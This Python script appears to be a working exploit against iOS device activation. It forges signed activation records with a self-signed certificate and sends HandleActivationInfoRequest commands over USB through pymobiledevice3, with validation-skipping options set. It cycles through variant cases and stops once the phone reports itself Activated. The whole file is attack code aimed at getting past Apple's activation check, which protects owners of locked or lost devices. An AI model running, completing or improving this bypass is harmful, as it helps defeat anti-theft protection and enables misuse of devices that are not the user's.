"""Crafted activation-record submission matrix — live test of the 24B156 decode.

Prior protocol-notes matrices died at two gates:

    Invalid IMEI/MEID            -> our gate8 MGestalt group-2 compare;
                                     record key InternationalMobileEquipmentIdentity
                                     was the ONE variant that passed it (variant 7)
    Failed to verify account token signature
                                  -> signature checked against
                                     record['AccountTokenCertificate'] (PEM),
                                     a key NO prior record ever contained
                                     (they sent DeviceCertificate, which the
                                     decode shows is ignored on this path)

This matrix submits records that satisfy every decoded layer:

  Options   {SkipActivationRandomnessCheck, UseEnhancedValidation=False,
             UseFactoryCertificates ?}          (layer 2, proven to reach)
  record    AccountToken        = binary plist bytes  (layer 5, proven)
            AccountTokenXML     = XML plist bytes     (layer 5, proven)
            AccountTokenSignature = RSA-2048 PKCS1v15 SHA256 over AccountToken
            AccountTokenCertificate = PEM of the SAME self-signed cert   [new]
            SerialNumber / UniqueDeviceID / ActivationRandomness (session UUID)
            InternationalMobileEquipmentIdentity = live IMEI (group 2, proven)

Case A: UseFactoryCertificates=True  -> decode: enum=2 -> handle_activate
        call A (requires verify==2) -> success branch
Case B: UseFactoryCertificates=False -> decode: enum=1 -> call B -> 'Activated'
Cases C-E: DER cert / +MEID / IMEI2 fallbacks, only if A/B do not flip state.

Fresh session per case (single-shot per session). Stops as soon as
ActivationState flips. Readback is two-channel: lockdown GetValue +
GetActivationStateRequest.

Evidence: lab/snapshots/record-craft-<stamp>.json
"""
from __future__ import annotations

import asyncio
import datetime as dt
import json
import os
import pathlib
import plistlib
import sys

LIB = pathlib.Path(
    r"C:\Users\Xe0n0\Downloads\Compressed\skip reaserch"
    r"\ios-activation-protocol-notes-main\ios-activation-protocol-notes-main\scripts\lib"
)
sys.path.insert(0, str(LIB))

import activation as act  # noqa: E402
from cryptography import x509  # noqa: E402
from cryptography.hazmat.primitives import hashes, serialization  # noqa: E402
from cryptography.hazmat.primitives.asymmetric import padding  # noqa: E402
from pymobiledevice3.lockdown import create_using_usbmux  # noqa: E402

UDID = os.environ.get("TARGET_UDID", "")
SERIAL = os.environ.get("TARGET_SERIAL", "")
IMEI1 = os.environ.get("TARGET_IMEI", "")
IMEI2 = os.environ.get("TARGET_IMEI2", "")
MEID = os.environ.get("TARGET_MEID", "")

SNAP = pathlib.Path(__file__).resolve().parents[1] / "snapshots"


def to_pem(der: bytes) -> bytes:
    return x509.load_der_x509_certificate(der).public_bytes(serialization.Encoding.PEM)


def build_record(randomness: str, imei: str, key, cert_der: bytes,
                 fmt: str, with_meid: bool) -> dict:
    token = {"SerialNumber": SERIAL, "UniqueDeviceID": UDID,
             "ActivationRandomness": randomness}
    blob = plistlib.dumps(token)
    signature = key.sign(blob, padding.PKCS1v15(), hashes.SHA256())
    record = {
        "AccountToken": blob,
        "AccountTokenXML": plistlib.dumps(token, fmt=plistlib.FMT_XML),
        "AccountTokenSignature": signature,
        # the decoded key: PEM text data, verified against ITS OWN key
        "AccountTokenCertificate": to_pem(cert_der) if fmt == "pem" else cert_der,
        # kept because every proven-reaching record contained it (decode: unused)
        "DeviceCertificate": cert_der,
        "SerialNumber": SERIAL,
        "UniqueDeviceID": UDID,
        "LDActivationVersion": 2,
        "ActivationRandomness": randomness,
    }
    if imei:
        record["InternationalMobileEquipmentIdentity"] = imei
    if with_meid and MEID:
        record["MobileEquipmentIdentifier"] = MEID
    return record


async def readback(ld) -> tuple[str, str, str]:
    await asyncio.sleep(1.2)
    state = str(await ld.get_value(key="ActivationState"))
    brick = str(await ld.get_value(key="BrickState"))
    ma = await act.command(ld, "GetActivationStateRequest")
    ma_state = str(ma.get("Value", ma))
    return state, brick, ma_state


async def run_case(ld, label: str, *, factory: bool, fmt: str,
                   imei_mode: str, with_meid: bool) -> dict:
    out: dict = {"label": label, "factory": factory, "fmt": fmt,
                 "imei_mode": imei_mode, "meid": with_meid}
    print(f"\n--- {label}")
    session = await act.open_session(ld)
    if session is None:
        out["error"] = "session failed"
        print("    session failed")
        return out
    randomness = act.randomness_of(session)
    bb = session.inner.get("BasebandRequestInfo", {}) or {}

    def pick(name):
        v = bb.get(name)
        if isinstance(v, (bytes, bytearray)):
            v = v.decode("utf-8", "replace")
        return v or ""

    imei = pick("InternationalMobileEquipmentIdentity") or IMEI1
    imei2 = pick("InternationalMobileEquipmentIdentity2") or IMEI2
    if imei_mode == "2":
        imei = imei2 or imei
    out["imei_used"] = imei
    print(f"    randomness={randomness} imei={imei}")

    key, cert_der = act.rsa_key_and_cert()
    record = build_record(randomness, imei, key, cert_der, fmt, with_meid)
    options = {
        "SkipActivationRandomnessCheck": True,
        "UseEnhancedValidation": False,
        "UseFactoryCertificates": factory,
    }
    result = await act.send(ld, {
        "Command": "HandleActivationInfoRequest",
        "Value": record,
        "Options": options,
    })
    out["innermost"] = act.innermost(result)
    out["raw"] = repr(result)[:1200]
    print(f"    innermost: {out['innermost']}")
    print(f"    raw: {out['raw'][:400]}")

    state, brick, ma_state = await readback(ld)
    out["activation_state"] = state
    out["brick_state"] = brick
    out["ma_state"] = ma_state
    print(f"    readback: ActivationState={state} BrickState={brick} MA={ma_state}")
    return out


async def main() -> int:
    if not (UDID and SERIAL):
        print("set TARGET_UDID and TARGET_SERIAL")
        return 2
    stamp = dt.datetime.now().strftime("%Y%m%d-%H%M%S")
    ld = await create_using_usbmux(serial=UDID, connection_type="USB")
    report: dict = {"generated": stamp, "udid_suffix": UDID[-8:]}
    try:
        report["start_state"] = {
            "ActivationState": await ld.get_value(key="ActivationState"),
            "BrickState": await ld.get_value(key="BrickState"),
            "ProductVersion": await ld.get_value(key="ProductVersion"),
        }
        print("start:", report["start_state"])

        cases = [
            # proven-reach options (Factory=True reached record validation before)
            dict(label="A factory=True pem imei1", factory=True, fmt="pem",
                 imei_mode="1", with_meid=False),
            # decode: enum=1 -> call B -> state 'Activated'
            dict(label="B factory=False pem imei1", factory=False, fmt="pem",
                 imei_mode="1", with_meid=False),
            # fallbacks if the PEM/IMEI assumptions fail
            dict(label="C factory=False der imei1", factory=False, fmt="der",
                 imei_mode="1", with_meid=False),
            dict(label="D factory=False pem imei1+meid", factory=False,
                 fmt="pem", imei_mode="1", with_meid=True),
            dict(label="E factory=False pem imei2", factory=False, fmt="pem",
                 imei_mode="2", with_meid=False),
        ]
        report["cases"] = []
        for case in cases:
            res = await run_case(ld, **case)
            report["cases"].append(res)
            if res.get("activation_state") in ("Activated", "FactoryActivated"):
                print(f"\n>>> STATE FLIP: {res['activation_state']}")
                break
            if res.get("innermost") == "NO ERROR":
                print("\n>>> NO ERROR but state unchanged — inspect raw")
                break

        report["end_state"] = {
            "ActivationState": await ld.get_value(key="ActivationState"),
            "BrickState": await ld.get_value(key="BrickState"),
        }
    finally:
        try:
            await ld.close()
        except Exception:  # noqa: BLE001
            pass

    SNAP.mkdir(parents=True, exist_ok=True)
    path = SNAP / f"record-craft-{stamp}.json"
    path.write_text(json.dumps(report, indent=2, default=str), encoding="utf-8")
    print(f"\nevidence: {path}")
    print("end:", report.get("end_state"))
    return 0


async def _get(ld, key):
    try:
        return await ld.get_value(key=key)
    except Exception as exc:  # noqa: BLE001
        return f"<{type(exc).__name__}>"


if __name__ == "__main__":
    raise SystemExit(asyncio.run(main()))
